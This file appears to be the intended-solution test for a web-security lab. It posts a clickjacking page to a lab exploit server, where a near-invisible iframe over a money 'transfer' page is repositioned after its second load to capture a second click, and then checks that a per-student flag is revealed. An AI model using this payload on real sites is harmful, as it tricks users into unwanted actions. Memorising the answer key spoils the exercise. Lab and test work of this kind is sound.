import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const page = (second: string) =>
  '<iframe id="f" src="https://app.northwind.example/transfer?to=you" style="position:absolute;left:80px;top:-120px;width:600px;height:900px;opacity:0.01;z-index:2"></iframe><script>var n=0;document.getElementById("f").addEventListener("load",function(){n++;if(n===2){' +
  second +
  '}});</script>';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await deliver(c, page('this.style.left="-180px";this.style.top="-240px";'));
  const r = await c.get('/objective');
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
